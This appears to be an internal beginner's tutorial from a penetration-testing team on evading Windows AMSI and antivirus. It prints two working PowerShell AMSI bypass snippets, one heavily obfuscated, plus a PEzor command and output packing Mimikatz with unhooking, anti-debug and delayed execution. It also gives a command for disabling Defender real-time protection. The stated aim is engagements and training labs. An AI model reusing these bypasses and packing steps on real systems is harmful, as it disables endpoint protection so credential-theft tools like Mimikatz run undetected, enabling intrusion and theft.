# Bypassing/Evading AV & AMSI 101

# - [Introduction – What is AV and AMSI?](#Bypassing/EvadingAV&AMSI101-Introduction–WhatisAVandAMSI?) - [What benefits does AMSI provide?](#Bypassing/EvadingAV&AMSI101-WhatbenefitsdoesAMSIprovide?) - [Why bypass AMSI & its benefits?](#Bypassing/EvadingAV&AMSI101-WhybypassAMSI&itsbenefits?) - [AMSI in action!](#Bypassing/EvadingAV&AMSI101-AMSIinaction!) - [Modifying Strings for Profit!](#Bypassing/EvadingAV&AMSI101-ModifyingStringsforProfit!) - [Bonus – Obfuscation](#Bypassing/EvadingAV&AMSI101-Bonus–Obfuscation) - [How to verify if AMSI is enabled?](#Bypassing/EvadingAV&AMSI101-HowtoverifyifAMSIisenabled?) - [How to turn off AMSI](#Bypassing/EvadingAV&AMSI101-HowtoturnoffAMSI) - [whoamsi](#Bypassing/EvadingAV&AMSI101-whoamsi) - [Words from the author:](#Bypassing/EvadingAV&AMSI101-Wordsfromtheauthor:) - [Roadmap](#Bypassing/EvadingAV&AMSI101-Roadmap) - [Credit and Thanks:](#Bypassing/EvadingAV&AMSI101-CreditandThanks:) - [Footnotes:](#Bypassing/EvadingAV&AMSI101-Footnotes:) - [References:](#Bypassing/EvadingAV&AMSI101-References:)

***This is intended to be a 101 topic.***

Wikipedia defines 101 as the following: *101 (pronounced ONE-oh-ONE) is a topic for beginners in any area. It has all the basic principles and concepts that are expected in a particular field.*

Please keep this in mind as you are reading through this.

# Introduction – What is AV and AMSI?

Most endpoint security products such as Antivirus (AV) software have been developed to scan for malicious files on disk, as this is a common attack vector. However, script-based attacks are becoming more and more common in attacks on Windows machines. Microsoft has attempted to combat this by developing a detection interface called Antimalware Scan Interface (AMSI).

AMSI is an interface which allows applications or services (third-party included) to scan a script’s content for malicious use. If a signature in the script is registered by the AMSI antimalware service provider (Windows Defender Antivirus by default), it will be blocked.

Scripts and malware can reside within volatile storage components such as RAM. This technique is often called (Fileless malware) and is often used to hide itself in memory which is sometimes harder to be detected by AV. The one drawback of this technique is that once the process or system is stopped or rebooted, the script or malware is removed unless it creates some form of persistence. This is where AMSI comes in as it can detect scripts that are written to memory or disk where they were previously able to run undetected. It is worth noting that AMSI is supported by Microsoft Defender Antivirus[[1]](https://www.microsoft.com/en-au/windows/comprehensive-security), which is included by default on all Windows 10 builds.

Microsoft has provided the image[[2]](https://docs.microsoft.com/en-us/windows/win32/amsi/how-amsi-helps) below to describe the AMSI architecture:

![](12b17bec64800112d0f36378df7c174db39b238d73038ba8ea98d9d4bbd188ac)

To put this into context, the following steps are what PowerShell does to integrate with AMSI:

1. When a PowerShell process is created, **AMSI.dll** is loaded from disk into its AMSI’s address space.
2. Within **ASMI.dll**, there’s a function known as **AmsiScanBuffer()**. This function is used to scan a script’s content.
3. In the PowerShell window, any supplied content would first be sent to **AmsiScanBuffer()**, before any execution takes place.
4. Next, **AmsiScanBuffer()** would communicate with the machine’s anti-virus to determine if any signatures have been created. If the content is considered malicious, it would be blocked.

Since AMSI relies on being loaded within the process executing the actual script, techniques to break or patch specific functions within AMSI.dll are well known.

# What benefits does AMSI provide?

AMSI provides common AV techniques which include but are not limited to:

- File and memory or stream scanning
- URL & IP reputation checks
- Hard drive & memory scanning
- Obfuscated text such as Base64 and XOR

# Why bypass AMSI & its benefits?

Bypassing AMSI is sometimes a requirement when on an engagement where using tools such as **Mimikatz**, **PowerUp**, **PowerView** and so on is needed. These tools can be used by cyber adversaries, hence the implementation of AMSI by Microsoft.

# AMSI in action!

AMSI bypasses are discovered daily by security researchers but are also frequently patched by Microsoft. This has caused researchers to come up with new bypass methods through trial and error.

The below screenshot shows how by simply executing the string **Invoke-Mimikatz**, AMSI complains.

![](827971badfabe6dd111aadf9557134d8a9cf4360e97bddcc3e6eaf98d910966f)

This means that anything further will definitely be blocked. The screenshot below shows AMSI blocking the execution of Mimikatz after it’s retrieved from GitHub and executed with arguments.

![](6c4f4ee6760788879adeb7e7b411c4ac7e404ad0d7ea4a124657b7e00943d840)

The screenshot below shows an example of successfully bypassing AMSI and executing **Invoke-Mimikatz.ps1** in memory:

![](954b88071eee429a767a24a9ba1551f158a0008af09f2327f1c9f248dfc40de0)

Below is the AMSI bypass that was used in the screenshot above.

```
$a = 'System.Management.Automation.A';$b = 'ms';$u = 'Utils'
$assembly = [Ref].Assembly.GetType(('{0}{1}i{2}' -f $a,$b,$u))
$field = $assembly.GetField(('a{0}iInitFailed' -f $b),'NonPublic,Static')
$field.SetValue($null,$true)
```

# Modifying Strings for Profit!

While the above AMSI bypass is currently not blocked by Microsoft, there is a good chance in the near future it will not be possible to bypass AMSI with the above strings. Because of this, the bypass will need to be modified for it to become effective again.

Below is a small modification to the **Invoke-Mimikatz** string which allows the command to execute without any complaints from AV.

![](0c2bbf84439e705dcd718c118b38a0e29e7a47375a25a331983b8a2f21b47112)

This technique can be further expanded and used to bypass AMSI as seen in the multi-line AMSI bypass above, however, a single-line string will be used rather than multi-line strings. The screenshot below shows an AMSI bypass (by Matt Graeber) that use to work in ~2016. It basically leverages **System.Management.Automation.AmsiUtils** to set the value to **null** which doesn’t allow AMSI to scan PowerShell functions. This does not require elevation. However, its blocked by Microsoft now as indicated below.

![](0ec88984fc5a3ee44103302a95ace00a43a5ede2403c7aec563393e05ac36594)

By applying obfuscation, concatenation and adding characters such as backticks and quotes, AMSI can be successfully bypassed again as shown below.

![](e3476e08eb00a9d5cc174a43f49cbb5e1a758f1c40f8fbc51fb67199815a7334)

Below is the AMSI bypass that was used in the screenshot above.

```
S`eT-It`em ( 'V'+'aR' + 'IA' + ('blE:1'+'q2') + ('uZ'+'x') ) ( [TYpE]( "{1}{0}"-F'F','rE' ) ) ; ( Get-varI`A`BLE ( ('1Q'+'2U') +'zX' ) -VaL )."A`ss`Embly"."GET`TY`Pe"(( "{6}{3}{1}{4}{2}{0}{5}" -f('Uti'+'l'),'A',('Am'+'si'),('.Man'+'age'+'men'+'t.'),('u'+'to'+'mation.'),'s',('Syst'+'em') ) )."g`etf`iElD"( ( "{0}{2}{1}" -f('a'+'msi'),'d',('I'+'nitF'+'aile') ),( "{2}{4}{0}{1}{3}" -f ('S'+'tat'),'i',('Non'+'Publ'+'i'),'c','c,' ))."sE`T`VaLUE"( ${n`ULl},${t`RuE} )
```

# Bonus – Obfuscation

All of the above can be avoided if Mimikatz is obfuscated in a way that is undetectable by AV.

The below example shows PEzor[[3]](https://github.com/phra/PEzor) being used to pack **mimikatz.exe**.

```
➜  PEzor git:(master) PEzor.sh -unhook -antidebug -text -self -sleep=120 mimikatz.exe -z 2

PEzor!! v1.0.0

[?] Unhook enabled

[?] Anti-debug enabled

[?] Payload will be put in .text section

[?] Self-executing payload

[*] Warning: -self requires -text and supports RX shellcode only

[?] Waiting 120 seconds before executing the payload

[?] Processing mimikatz.exe

[?] PE detected: mimikatz.exe: PE32+ executable (console) x86-64, for MS Windows

[?] Executing donut

  [ Donut shellcode generator v0.9.3

  [ Copyright (c) 2019 TheWover, Odzhan

  [ Instance type : Embedded

  [ Module file   : "mimikatz.exe"

  [ Entropy       : Random names + Encryption

  [ Compressed    : aPLib (Reduced by 54%)

  [ File type     : EXE

  [ Target CPU    : x86+amd64

  [ AMSI/WDLP     : continue

  [ Shellcode     : "/tmp/shellcode.cpp.donut"

[?] Building executable

[!] Done! Check /opt/PEzor/mimikatz.packed.exe: PE32+ executable (console) x86-64 (stripped to external PDB), for MS Windows
```

Once packed, it was executed on a Windows machine. The PEzor command shows that a sleep of 120 seconds was used which means the executable waits 120 seconds before executing. This is a common technique that is used to evade AV.

![](210e0761f86d370fa652bdd161bc9f0e78825e4b20fc6ebffc298f0a5a143f27)

The below screenshot shows that Mimikatz was not detected by Microsoft Defender Antivirus when manually scanned.

![](c5108b7503793bcb9236a74be8d4d62bbfebb34aa63ed7a95c0d3fac5b0d4a50)

The executable was uploaded to VirusTotal to check the detection rate. This is not something recommended when trying to create executables or scripts to bypass AV as it gives VirusTotal a sample of the application which can lead to the signature being blocked in the future and will force users to discover new AV evasion techniques. (sometimes not a bad thing to learn more techniques!)

The below screenshot shows Mimikatz being renamed in case VirusTotal detects common file names and was uploaded. (Note: This binary was created in 2020 for a HackTheBox lab and is still being utilized to this day for various engagements and labs)

![](c960d80a57b81b2b899cfb28cd5b969440ba0d8ee2bad4b6f74cf7905fc6daff)

Out of 70 vendors, Cybereason was the only vendor to detect malicious behavior. While ‘cutecats.exe’ was flagged, it still shows as ‘Undetected’ and might still execute if a user executed the file on a system using Cybereason. (Detected but not prevented)

# How to verify if AMSI is enabled?

Most modern up to date Windows 10 builds come with AMSI preinstalled and configured.

To determine if AMSI is configured on a system, spawn Task Manager directly in Windows 10 by pressing **CTRL+SHIFT+ESC**. Once Task Manager opens, press the **View** tab and if the “Antimalware Service Executable” process is present, then AMSI is enabled, providing the service is running. The screenshot below depicts this.

![](36358081c24c3ec9e19fb565fdee6e26b09ba6d29b78212cde514e3fd47fa897)

Another check that can be used to determine if AMSI is running, is executing the below commands in PowerShell. The ‘**amsicontext**’ phrase and the **AMSI Test Sample** are strings that intentionally triggers AMSI when used in PowerShell. The below screenshots depicts this.

![](cc7b8b30fbd08b03cfb98c06ceb414e567140903697c98b66419178fe3e5ed5c)

Note: these commands will appear in Anti-Virus/EDR logs (if logging is enabled). It is not recommended to continuously runs these commands on an engagement as this can cause raised eyebrows with the blue team (if they have one). Doing this on a test lab is fine.

Note #2: If AMSI is bypassed, these strings will not be detected by AV.

# How to turn off AMSI

It *was*possible to turn off Microsoft's 'Real-time protection' via a PowerShell command to prevent AMSI from detecting malicious strings & scripts, however, as of <TBC> Microsoft update, disabling 'Real-time protection' via PowerShell as Administrator does not work as of now. This is because Tamper Protection (when enabled) prevents the following command: "**Set-MpPreference -DisableRealtimeMonitoring $true**" from running as shown below.

![](e3414b5d08f1ca6e16466b36841af45aa23ea1c2cc2f4f526f8c18281176c411)

This can still be done via the GUI by turning off 'Real-time protection' as shown below. (It can be done via the registry, however, a reboot may be required which can be destructive on a production environment)

![](95818b544158a34605833c10af37461553866b81aa8d28281a979191093d9e26)

While this is not the most Operations Security (OPSEC) method, this can be done only by a higher privileged account such as a user with 'NT SYSTEM' or Local Administrator access. As a lower privilege account, users cannot disable Defender by default unless it is configured to allow lower privileged users to do so.

# whoamsi

[whoamsi](https://github.com/subat0mik/whoamsi) is a GitHub repo which is designed to track security vendors' use of Microsoft's Antimalware Scan Interface.

# Words from the author:

I would like to add some disclaimers around this topic. Firstly, I am not claiming to be an expert in this field. I have a huge interest and I have been researching this topic on and off for a while now. Secondly, if you find any mistakes in this post, please feel free to correct me and/or add further clarification to something yourself (just remember, this is a 101 topic, please do not add anything overly complex as beginners may find it hard to comprehend). Please hit the 'Notify watchers' button after you modify this page so I know what you changed. Additionally, you can ping me on Teams or email me if you want something addressed and I can do it myself. That also goes for if you want help with something AMSI/AV related, I am happy to provide assistance if possible. If you want to just chat about this topic, I am also open for discussion! :smile:

This blog post has been created after two PowerPoint presentations were presented at VIC STA TechTalks which can be viewed below:

|  |  |  |  |
| --- | --- | --- | --- |
| December 2021 | Bypassing AMSI 101 | Adrian Gigliotti | <https://web.microsoftstream.com/video/2e4142cb-0247-41af-8c57-404d11de6b23> |
| February 2022 | Bypassing AV & AMSI 101 (Part 2) | Adrian Gigliotti | [https://web.microsoftstream.com/video/5e469a35-962f-491a-8f1a-a61e032a17ad](https://web.microsoftstream.com/video/5e469a35-962f-491a-8f1a-a61e032a17ad?list=studio) |

# Roadmap

Short term: Add more AMSI & AV bypass techniques whilst keeping them as simple as possible to understand and perform  
Medium term: Research more techniques that can help others in real world engagements or learning labs  
Long term: Develop a tool/script that obfuscates/appends AV/AMSI bypasses to the file. Think of something like: [https://amsi.fail](https://amsi.fail/)

# Credit and Thanks:

- Wade Alcorn & [Liam O'Shannessy](/display/~loshannessy@cybercx.com) for giving me the opportunity to perform R&D on this topic
- Aaron Burrows & Roger Torres for reviewing this page when it was in document form

# Footnotes:

[[1]](#_ftnref1)  <https://www.microsoft.com/en-au/windows/comprehensive-security>

[[2]](#_ftnref2)  <https://docs.microsoft.com/en-us/windows/win32/amsi/how-amsi-helps>

[[3]](#_ftnref1)  <https://github.com/phra/PEzor>

# References:

Below are some good links to AMSI resources:

- <https://medium.com/@byte_St0rm/adventures-in-the-wonderful-world-of-amsi-25d235eb749c> (thanks to [Unknown User (msleeman@cybercx.com)](/display/~msleeman@cybercx.com) for putting together a great article)
- [AMSI](/display/STA/AMSI) (A brief Confluence page on AMSI created by an ex CyberCX colleague)